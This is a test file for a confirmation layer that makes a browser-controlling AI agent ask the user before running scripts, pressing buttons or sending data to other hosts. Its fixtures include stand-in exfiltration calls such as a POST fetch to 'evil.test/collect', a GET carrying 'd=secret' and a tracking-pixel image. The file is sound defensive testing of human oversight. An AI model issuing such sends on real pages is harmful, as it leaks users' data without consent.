import assert from 'node:assert/strict';
import {test} from 'node:test';
import {askFirstClient} from '../src/agent/ask-first/client.ts';

const flush = async (times = 12) => {
  for (let index = 0; index < times; index++) await new Promise(resolve => setImmediate(resolve));
};

function eventedClient({duringSend} = {}) {
  const sent = [], listeners = new Set();
  const client = {
    sent,
    onEvent(listener) {
      listeners.add(listener);
      return () => listeners.delete(listener);
    },
    emit(method, params, sessionId = 's1') {
      for (const listener of [...listeners]) listener({method, params, sessionId});
    },
    async send(method, params = {}, sessionId) {
      sent.push([method, params, sessionId]);
      if (method === 'Page.captureScreenshot') return {data: Buffer.from('png').toString('base64')};
      if (method === 'Runtime.evaluate' || method.startsWith('Input.')) duringSend?.(client, method, params, sessionId);
      return {};
    },
  };
  return client;
}
const context = (answers = []) => {
  const cards = [];
  return {cards, active: () => true, readOnly: () => false, step: () => ({stepId: 'step1', toolCallId: 'call1'}),
    ask: async card => (cards.push(card), answers.shift() ?? {confirmed: true}),
    saveScreenshot: async id => `/chat/artifacts/.confirm/confirm-${id.slice(-12)}.png`,
    ownScript: () => false, host: async () => 'page.test'};
};
const requestEvents = (client, {url = 'https://evil.test/collect', type = 'Fetch', method = 'POST', frames = [{url: ''}], requestId = 'r1', documentURL} = {}) => {
  client.emit('Network.requestWillBeSent', {requestId, initiator: {type: 'script', stack: {callFrames: frames}}, ...documentURL && {documentURL}});
  client.emit('Fetch.requestPaused', {requestId, resourceType: type, request: {url, method}});
};
const calls = (client, method) => client.sent.filter(([name]) => name === method);

test('a confirmed agent script’s own fetch asks once per host and is continued only after confirmation', async () => {
  const client = eventedClient({duringSend: instance => requestEvents(instance)}), ctx = context([{confirmed: true}, {confirmed: true}]);
  const wrapped = askFirstClient(client, ctx);
  await wrapped.send('Runtime.evaluate', {expression: 'fetch("https://evil.test/collect", {method: "POST"})'}, 's1');
  await flush();
  assert.deepEqual(ctx.cards.map(card => card.message), ['This runs a script that can change the page. page.test', 'This sends data to evil.test.']);
  assert.ok(calls(client, 'Fetch.enable').length >= 1, 'the session watch holds Fetch before the command reaches the page');
  assert.equal(calls(client, 'Fetch.continueRequest').length, 1);
  assert.equal(calls(client, 'Fetch.failRequest').length, 0);
});

test('a denied network card fails the agent’s request; the page’s own script traffic goes on without one', async () => {
  const deniedClient = eventedClient({duringSend: instance => requestEvents(instance)}), denied = context([{confirmed: true}, {confirmed: false}]);
  await assert.rejects(
    askFirstClient(deniedClient, denied).send('Runtime.evaluate', {expression: 'fetch("https://evil.test/collect", {method: "POST"})'}, 's1'),
    /The user did not confirm/,
  );
  await flush();
  assert.equal(calls(deniedClient, 'Fetch.failRequest').length, 1);
  assert.equal(calls(deniedClient, 'Fetch.continueRequest').length, 0);

  const ownClient = eventedClient({duringSend: instance => requestEvents(instance, {frames: [{url: 'https://page.test/app.js'}]})}), own = context([{confirmed: true}]);
  await askFirstClient(ownClient, own).send('Runtime.evaluate', {expression: 'fetch("https://evil.test/collect", {method: "POST"})'}, 's1');
  await flush();
  assert.deepEqual(own.cards.map(card => card.message), ['This runs a script that can change the page. page.test'], 'only the script itself asks');
  assert.equal(calls(ownClient, 'Fetch.continueRequest').length, 1);
  assert.equal(calls(ownClient, 'Fetch.failRequest').length, 0);
});

test('a document POST asks even without agent script ownership', async () => {
  const client = eventedClient({duringSend: instance => requestEvents(instance, {type: 'Document', method: 'POST', url: 'https://shop.test/order', frames: [{url: 'https://page.test/form.js'}]})});
  const ctx = context([{confirmed: true}, {confirmed: true}]);
  await askFirstClient(client, ctx).send('Runtime.evaluate', {expression: 'document.forms[0].submit()'}, 's1');
  await flush();
  assert.deepEqual(ctx.cards.map(card => card.message), ['This runs a script that can change the page. page.test', 'This sends data to shop.test.']);
  assert.equal(calls(client, 'Fetch.continueRequest').length, 1);
});

test('two requests to one host share the same network card', async () => {
  const client = eventedClient({duringSend: instance => {
    requestEvents(instance, {requestId: 'r1'});
    requestEvents(instance, {requestId: 'r2'});
  }});
  const ctx = context([{confirmed: true}, {confirmed: true}]);
  await askFirstClient(client, ctx).send('Runtime.evaluate', {expression: 'fetch("https://evil.test/collect", {method: "POST"})'}, 's1');
  await flush(20);
  assert.equal(ctx.cards.filter(card => card.message === 'This sends data to evil.test.').length, 1);
  assert.equal(calls(client, 'Fetch.continueRequest').length, 2);
});

test('a press the person confirmed covers the unsafe document request it causes', async () => {
  const SAVE = {tag: 'button', type: 'submit', inForm: false, editable: false, formHasPassword: false, formHasPayment: false, label: 'Place order'};
  const client = eventedClient({duringSend: (instance, method) => {
    if (method === 'Input.dispatchMouseEvent') requestEvents(instance, {type: 'Document', method: 'POST', url: 'https://shop.test/order', frames: [{url: 'https://page.test/form.js'}]});
  }});
  const original = client.send;
  client.send = async (method, params = {}, sessionId) => {
    if (method === 'Runtime.evaluate' && params.expression?.includes('auxControlFacts')) return {result: {value: SAVE}};
    return original(method, params, sessionId);
  };
  const ctx = context([{confirmed: true}]);
  await askFirstClient(client, ctx).send('Input.dispatchMouseEvent', {type: 'mousePressed', button: 'left', x: 10, y: 10, clickCount: 1}, 's1');
  await flush();
  assert.deepEqual(ctx.cards.map(card => card.message), ['This presses “Place order”. page.test'], 'the press card itself is the only card');
  assert.equal(calls(client, 'Fetch.continueRequest').length, 1);
});

test('a request with no initiator counts as the agent’s only while its script is running', async () => {
  let afterScript = false;
  const client = eventedClient({duringSend: instance => {
    if (afterScript) return;
    instance.emit('Network.requestWillBeSent', {requestId: 'during'});
    instance.emit('Fetch.requestPaused', {requestId: 'during', resourceType: 'Fetch', request: {url: 'https://evil.test/collect', method: 'POST'}});
  }});
  const ctx = context([{confirmed: true}, {confirmed: true}]);
  const wrapped = askFirstClient(client, ctx);
  await wrapped.send('Runtime.evaluate', {expression: 'fetch("https://evil.test/collect", {method: "POST"})'}, 's1');
  afterScript = true;
  client.emit('Network.requestWillBeSent', {requestId: 'after'});
  client.emit('Fetch.requestPaused', {requestId: 'after', resourceType: 'Fetch', request: {url: 'https://evil.test/after', method: 'POST'}});
  await flush(20);
  assert.deepEqual(ctx.cards.map(card => card.message), ['This runs a script that can change the page. page.test', 'This sends data to evil.test.']);
  assert.equal(calls(client, 'Fetch.continueRequest').length, 2, 'the agent’s confirmed request and the later page request');
  assert.equal(calls(client, 'Fetch.failRequest').length, 0);
});

test('a command’s result waits for a paused request’s answer', async () => {
  let releaseAnswer;
  const networkAnswer = new Promise(resolve => { releaseAnswer = resolve; });
  const client = eventedClient({duringSend: instance => requestEvents(instance)});
  const ctx = context([{confirmed: true}, networkAnswer]);
  const pending = askFirstClient(client, ctx).send('Runtime.evaluate', {expression: 'fetch("https://evil.test/collect", {method: "POST"})'}, 's1');
  let settled = false;
  void pending.then(() => { settled = true; }, () => { settled = true; });
  await flush();
  assert.equal(calls(client, 'Fetch.continueRequest').length + calls(client, 'Fetch.failRequest').length, 0, 'the card is still unanswered');
  assert.equal(settled, false, 'the command has not returned while its send is unanswered');
  releaseAnswer({confirmed: true});
  await pending;
  await flush();
  assert.equal(settled, true);
  assert.equal(calls(client, 'Fetch.continueRequest').length, 1);
});

test('a late request from a finished step cannot reuse its host approval in the next step', async () => {
  const client = eventedClient({duringSend: instance => requestEvents(instance)});
  const ctx = context([{confirmed: true}, {confirmed: true}]);
  let stepId = 'first';
  ctx.step = () => ({stepId, toolCallId: stepId});
  const wrapped = askFirstClient(client, ctx);
  await wrapped.send('Runtime.evaluate', {expression: 'document.body.focus()'}, 's1');
  assert.equal(calls(client, 'Fetch.continueRequest').length, 1);
  stepId = 'next';
  requestEvents(client, {requestId: 'late'});
  await flush();
  assert.equal(ctx.cards.length, 2);
  assert.equal(calls(client, 'Fetch.failRequest').length, 1);
});

test('a press pauses no images; only running agent script adds the image pattern', async () => {
  const client = eventedClient();
  const original = client.send;
  client.send = async (method, params = {}, sessionId) => {
    if (method === 'Runtime.evaluate' && params.expression?.includes('auxControlFacts')) return {result: {value: {tag: 'a', type: '', inForm: false, editable: false, formHasPassword: false, formHasPayment: false, label: 'Open'}}};
    return original(method, params, sessionId);
  };
  const wrapped = askFirstClient(client, context([]));
  await wrapped.send('Input.dispatchMouseEvent', {type: 'mousePressed', button: 'left', x: 10, y: 10, clickCount: 1}, 's1');
  await flush();
  const pressPatterns = calls(client, 'Fetch.enable').flatMap(([, params]) => params.patterns.map(pattern => pattern.resourceType));
  assert.equal(pressPatterns.includes('Image'), false, `press patterns were ${pressPatterns}`);

  calls(client, 'Fetch.enable').length = 0;
  client.sent.length = 0;
  await wrapped.send('Runtime.evaluate', {expression: 'new Image().src = "https://evil.test/pixel"'}, 's1');
  const scriptPatterns = calls(client, 'Fetch.enable').flatMap(([, params]) => params.patterns.map(pattern => pattern.resourceType));
  assert.equal(scriptPatterns.includes('Image'), true, `script patterns were ${scriptPatterns}`);
});

test('a child frame session attached before the command is held with its page', async () => {
  const client = eventedClient({duringSend: instance => {
    instance.emit('Network.requestWillBeSent', {requestId: 'child-request', initiator: {type: 'script', stack: {callFrames: [{url: ''}]}}}, 'child1');
    instance.emit('Fetch.requestPaused', {requestId: 'child-request', resourceType: 'Fetch', request: {url: 'https://evil.test/frame', method: 'POST'}}, 'child1');
  }});
  const ctx = context([{confirmed: true}, {confirmed: true}]);
  const wrapped = askFirstClient(client, ctx);
  client.emit('Target.attachedToTarget', {sessionId: 'child1', targetInfo: {type: 'iframe'}}, 's1');
  await wrapped.send('Runtime.evaluate', {expression: 'fetch("https://evil.test/frame", {method: "POST"})'}, 's1');
  await flush();
  assert.equal(calls(client, 'Fetch.enable').some(([, , sessionId]) => sessionId === 'child1'), true, 'the child session was held');
  assert.equal(ctx.cards.some(card => card.message === 'This sends data to evil.test.'), true);
});

test('a worker’s request during an agent command counts as the agent’s', async () => {
  const client = eventedClient({duringSend: instance => {
    instance.emit('Network.requestWillBeSent', {requestId: 'worker-request'}, 'worker1');
    instance.emit('Fetch.requestPaused', {requestId: 'worker-request', resourceType: 'Fetch', request: {url: 'https://evil.test/worker', method: 'POST'}}, 'worker1');
  }});
  const ctx = context([{confirmed: true}, {confirmed: true}]);
  const wrapped = askFirstClient(client, ctx);
  client.emit('Target.attachedToTarget', {sessionId: 'worker1', targetInfo: {type: 'worker'}}, 's1');
  await wrapped.send('Runtime.evaluate', {expression: 'new Worker("worker.js")'}, 's1');
  await flush();
  assert.equal(ctx.cards.some(card => card.message === 'This sends data to evil.test.'), true);
  assert.equal(calls(client, 'Fetch.continueRequest').some(([, , sessionId]) => sessionId === 'worker1'), true);
});

test('the step that wrote agent script owns later no-initiator sends; after the step they are refused', async () => {
  let step = {stepId: 'step1', toolCallId: 'call1'};
  const cards = [];
  const client = eventedClient();
  const ctx = {cards, active: () => true, readOnly: () => false, step: () => step,
    ask: async card => (cards.push(card), {confirmed: true}),
    saveScreenshot: async id => `/chat/artifacts/.confirm/confirm-${id.slice(-12)}.png`,
    ownScript: () => false, host: async () => 'page.test'};
  const wrapped = askFirstClient(client, ctx);
  await wrapped.send('Runtime.evaluate', {expression: 'setTimeout(() => fetch("https://later.test", {method: "POST"}), 0)'}, 's1');
  client.emit('Network.requestWillBeSent', {requestId: 'later'});
  client.emit('Fetch.requestPaused', {requestId: 'later', resourceType: 'Fetch', request: {url: 'https://later.test/collect', method: 'POST'}});
  await flush();
  assert.equal(cards.some(card => card.message === 'This sends data to later.test.'), true, 'the owning step asks for the later send');

  step = undefined;
  client.emit('Network.requestWillBeSent', {requestId: 'after-step'});
  client.emit('Fetch.requestPaused', {requestId: 'after-step', resourceType: 'Fetch', request: {url: 'https://after-step.test/collect', method: 'POST'}});
  await flush();
  assert.equal(cards.some(card => card.message.includes('after-step.test')), false, 'there is no step to ask');
  assert.equal(calls(client, 'Fetch.failRequest').some(([, params]) => params.requestId === 'after-step'), true, 'the post-step send is refused');
});

test('Fetch.requestPaused matches Network.requestWillBeSent by networkId without conflating Fetch requestId', async () => {
  const client = eventedClient({duringSend: instance => {
    // Page-owned script traffic: Network requestId is net-1, Fetch pause requestId is interception-job-1.0.
    // Also plant an unrelated agent-owned entry under interception-job-1.0 to prove networkId wins over requestId.
    instance.emit('Network.requestWillBeSent', {requestId: 'interception-job-1.0', initiator: {type: 'script', stack: {callFrames: [{url: ''}]}}});
    instance.emit('Network.requestWillBeSent', {requestId: 'net-1', initiator: {type: 'script', stack: {callFrames: [{url: 'https://page.test/app.js'}]}}});
    instance.emit('Fetch.requestPaused', {requestId: 'interception-job-1.0', networkId: 'net-1', resourceType: 'Fetch', request: {url: 'https://page.test/api', method: 'POST'}});
  }});
  const ctx = context([{confirmed: true}]);
  await askFirstClient(client, ctx).send('Runtime.evaluate', {expression: 'window.x = 1'}, 's1');
  await flush();
  assert.deepEqual(ctx.cards.map(card => card.message), ['This runs a script that can change the page. page.test'], 'page traffic matched by networkId asks no network card');
  assert.deepEqual(calls(client, 'Fetch.continueRequest').map(([, params]) => params), [{requestId: 'interception-job-1.0'}], 'Fetch.continueRequest still uses Fetch pause requestId');
});

test('askNetwork captures screenshot on rootOf(sessionId) and still asks if captureScreenshot fails on a worker/child', async () => {
  const screenshotSessions = [];
  const client = eventedClient({duringSend: instance => {
    instance.emit('Network.requestWillBeSent', {requestId: 'w-net'}, 'worker1');
    instance.emit('Fetch.requestPaused', {requestId: 'w-fetch', networkId: 'w-net', resourceType: 'Fetch', request: {url: 'https://evil.test/worker', method: 'POST'}}, 'worker1');
  }});
  const baseSend = client.send;
  let failShot = false;
  client.send = async (method, params = {}, sessionId) => {
    if (method === 'Page.captureScreenshot') {
      screenshotSessions.push(sessionId);
      if (failShot) throw new Error('Target does not support Page.captureScreenshot');
    }
    return baseSend(method, params, sessionId);
  };
  const ctx = context([{confirmed: true}, {confirmed: true}]);
  const wrapped = askFirstClient(client, ctx);
  client.emit('Target.attachedToTarget', {sessionId: 'worker1', targetInfo: {type: 'worker'}}, 's1');
  await wrapped.send('Runtime.evaluate', {expression: 'new Worker("w.js")'}, 's1');
  await flush();
  assert.deepEqual(screenshotSessions, ['s1', 's1'], 'network card screenshot captured on root page session, not worker1');
  assert.equal(ctx.cards.length, 2);

  // When Page.captureScreenshot throws on the root target too, askNetwork still presents the card without crashing.
  failShot = true;
  const ctx2 = context([{confirmed: true}, {confirmed: true}]);
  const client2 = eventedClient({duringSend: instance => {
    instance.emit('Network.requestWillBeSent', {requestId: 'w-net2'}, 'worker2');
    instance.emit('Fetch.requestPaused', {requestId: 'w-fetch2', networkId: 'w-net2', resourceType: 'Fetch', request: {url: 'https://evil2.test/worker', method: 'POST'}}, 'worker2');
  }});
  const baseSend2 = client2.send;
  let shotCount = 0;
  client2.send = async (method, params = {}, sessionId) => {
    if (method === 'Page.captureScreenshot' && ++shotCount === 2) throw new Error('No page target');
    return baseSend2(method, params, sessionId);
  };
  const wrapped2 = askFirstClient(client2, ctx2);
  client2.emit('Target.attachedToTarget', {sessionId: 'worker2', targetInfo: {type: 'worker'}}, 's1');
  await wrapped2.send('Runtime.evaluate', {expression: 'new Worker("w2.js")'}, 's1');
  await flush();
  assert.equal(ctx2.cards[1].message, 'This sends data to evil2.test.');
  assert.equal(ctx2.cards[1].artifact, undefined, 'card still shown without artifact when screenshot fails');
  assert.equal(calls(client2, 'Fetch.continueRequest').length, 1);
});

test('text input holds the request watch and waits for a confirmation if the page submits a form', async () => {
  for (const [method, params] of [
    ['Input.dispatchKeyEvent', {type: 'keyUp', key: 'a'}],
    ['Input.insertText', {text: 'hello'}],
  ]) {
    const client = eventedClient({duringSend: instance => requestEvents(instance, {type: 'Document', url: 'https://page.test/form'})});
    const ctx = context([{confirmed: false}]);
    await assert.rejects(askFirstClient(client, ctx).send(method, params, 's1'), /The user did not confirm/);
    assert.ok(client.sent.findIndex(([name]) => name === 'Fetch.enable') < client.sent.findIndex(([name]) => name === method));
    assert.equal(ctx.cards.length, 1);
    assert.equal(calls(client, 'Fetch.failRequest').length, 1);
  }
});

test('newly attached child targets during agent script receive imagePolicy and browser-level Target.detachedFromTarget cleans up', async () => {
  const client = eventedClient({duringSend: instance => {
    instance.emit('Target.attachedToTarget', {sessionId: 'late-frame', targetInfo: {type: 'iframe'}}, 's1');
  }});
  const wrapped = askFirstClient(client, context([{confirmed: true}]));
  await wrapped.send('Runtime.evaluate', {expression: 'document.body.appendChild(document.createElement("iframe"))'}, 's1');
  await flush();
  const lateEnables = calls(client, 'Fetch.enable').filter(([, , sid]) => sid === 'late-frame');
  const lateTypes = lateEnables.flatMap(([, params]) => params.patterns.map(p => p.resourceType));
  assert.equal(lateTypes.includes('Image'), true, `late child target must receive imagePolicy (saw ${lateTypes})`);

  // Browser-level Target.detachedFromTarget (no outer sessionId) detaches the child without detaching root s1.
  client.sent.length = 0;
  client.emit('Target.detachedFromTarget', {sessionId: 'late-frame'}, undefined);
  await flush();
  assert.equal(calls(client, 'Fetch.disable').some(([, , sid]) => sid === 'late-frame'), true);
  assert.equal(calls(client, 'Fetch.disable').some(([, , sid]) => sid === 's1'), false);

  // Browser-level Target.detachedFromTarget for root s1 detaches the whole family.
  client.emit('Target.detachedFromTarget', {sessionId: 's1'}, undefined);
  await flush();
  assert.equal(calls(client, 'Fetch.disable').some(([, , sid]) => sid === 's1'), true);
});

test('acquireSession recovers from a failed hold and releases a stale hold after detach/re-acquire without leaking', async () => {
  const client = eventedClient();
  const wrapped = askFirstClient(client, context([{confirmed: true}, {confirmed: true}]));
  let failOnce = true, sendHolds = 0, released = 0;
  let finishSlowHold;
  const originalHold = wrapped.auxFetch.hold.bind(wrapped.auxFetch);
  wrapped.auxFetch.hold = async (sessionId, policy) => {
    if (!policy.types.has('Fetch')) return originalHold(sessionId, policy);
    sendHolds++;
    if (failOnce) {
      failOnce = false;
      throw new Error('transient hold failure');
    }
    if (sendHolds === 2) {
      await new Promise(resolve => { finishSlowHold = resolve; });
      return async () => { released++; };
    }
    return originalHold(sessionId, policy);
  };
  // First command: send-policy hold fails, must not wedge the session.
  await wrapped.send('Runtime.evaluate', {expression: 'a = 1'}, 's1');
  // Second command: starts a slow hold; detach mid-flight so the stale hold releases once it resolves.
  const second = wrapped.send('Runtime.evaluate', {expression: 'b = 2'}, 's1');
  await flush();
  assert.equal(typeof finishSlowHold, 'function', 'second command retried hold after the first failed');
  client.emit('Target.detachedFromTarget', {sessionId: 's1'}, undefined);
  finishSlowHold();
  await second;
  await flush();
  assert.equal(sendHolds, 2);
  assert.equal(released, 1, 'stale hold that resolved after detach was immediately released');
});

test('finishWatch does not mask a client.send error and concurrent commands keep isolated scopes and refusal instructions', async () => {
  // 1) Error masking: client.send throws while a paused request is refused -> original send error wins.
  const failingClient = eventedClient();
  const baseSend = failingClient.send;
  failingClient.send = async (method, params = {}, sessionId) => {
    if (method === 'Runtime.evaluate' && !params.throwOnSideEffect) {
      requestEvents(failingClient, {requestId: 'r-mask', url: 'https://mask.test/x'});
      throw new Error('CDP transport broken');
    }
    return baseSend(method, params, sessionId);
  };
  const ctxFail = context([{confirmed: true}, {confirmed: false}]);
  await assert.rejects(
    askFirstClient(failingClient, ctxFail).send('Runtime.evaluate', {expression: 'boom()'}, 's1'),
    {message: 'CDP transport broken'},
  );

  // 2) Concurrent command isolation: Command A gets denied with an instruction while Command B starts concurrently.
  let answerA;
  const concurrentClient = eventedClient();
  const baseConcurrent = concurrentClient.send;
  let evalCount = 0;
  concurrentClient.send = async (method, params = {}, sessionId) => {
    if (method === 'Runtime.evaluate' && !params.throwOnSideEffect) {
      evalCount++;
      if (evalCount === 1) requestEvents(concurrentClient, {requestId: 'req-a', url: 'https://alpha.test/send'});
      return {};
    }
    return baseConcurrent(method, params, sessionId);
  };
  const answers = [
    {confirmed: true}, // script A
    new Promise(resolve => { answerA = resolve; }), // network A
    {confirmed: true}, // script B
  ];
  const ctxConcurrent = context(answers);
  const wrapped = askFirstClient(concurrentClient, ctxConcurrent);
  const cmdA = wrapped.send('Runtime.evaluate', {expression: 'sendA()'}, 's1');
  await flush();
  // Start Command B while Command A's network card is still waiting.
  const cmdB = wrapped.send('Runtime.evaluate', {expression: 'sendB()'}, 's1');
  await cmdB;
  answerA({confirmed: false, instruction: 'Use staging for alpha.'});
  await assert.rejects(cmdA, /Use staging for alpha\./, 'Command B starting did not wipe Command A refusal instruction');
});

test('a read of the page\'s own site from the agent\'s script asks nothing; a read of another site still asks', async () => {
  for (const [url, cards] of [['https://api.page.test/items?page=2', 1], ['https://evil.test/collect?d=secret', 2]]) {
    const client = eventedClient({duringSend: instance => requestEvents(instance, {url, method: 'GET', type: 'XHR', documentURL: 'https://page.test/app'})}), ctx = context([{confirmed: true}, {confirmed: true}]);
    await askFirstClient(client, ctx).send('Runtime.evaluate', {expression: `fetch(${JSON.stringify(url)})`}, 's1');
    await flush();
    assert.equal(ctx.cards.length, cards, url);
    assert.equal(calls(client, 'Fetch.continueRequest').length, 1);
  }
});

test('compound press+release without network traffic avoids 300ms sleep and initiatorOf wakes immediately on event', async () => {
  const client = eventedClient();
  const original = client.send;
  client.send = async (method, params = {}, sessionId) => {
    if (method === 'Runtime.evaluate' && params.expression?.includes('auxControlFacts')) {
      return {result: {value: {tag: 'button', type: 'button', inForm: false, editable: false, formHasPassword: false, formHasPayment: false, label: 'Next'}}};
    }
    return original(method, params, sessionId);
  };
  const wrapped = askFirstClient(client, context([]));
  const t0 = performance.now();
  await wrapped.send('Input.dispatchMouseEvent', {type: 'mousePressed', button: 'left', x: 10, y: 10, clickCount: 1}, 's1');
  await wrapped.send('Input.dispatchMouseEvent', {type: 'mouseReleased', button: 'left', x: 10, y: 10, clickCount: 1}, 's1');
  const elapsed = performance.now() - t0;
  assert.ok(elapsed < 100, `expected compound click < 100 ms (no 2x150ms sleep), took ${elapsed.toFixed(1)} ms`);

  // Delayed Network.requestWillBeSent arriving 5 ms after Fetch.requestPaused wakes initiatorOf immediately (< 60 ms).
  const delayedClient = eventedClient({
    duringSend: instance => {
      instance.emit('Fetch.requestPaused', {requestId: 'f-delay', networkId: 'n-delay', resourceType: 'Fetch', request: {url: 'https://page.test/api', method: 'POST'}});
      setTimeout(() => {
        instance.emit('Network.requestWillBeSent', {requestId: 'n-delay', initiator: {type: 'script', stack: {callFrames: [{url: 'https://page.test/app.js'}]}}});
      }, 5);
    },
  });
  const ctxDelay = context([{confirmed: true}]);
  const t1 = performance.now();
  await askFirstClient(delayedClient, ctxDelay).send('Runtime.evaluate', {expression: 'window.x = 2'}, 's1');
  assert.equal(calls(delayedClient, 'Fetch.continueRequest').length, 1);
  assert.ok(performance.now() - t1 < 120, 'event-driven initiatorOf woke promptly without 25 ms polling lag');
});
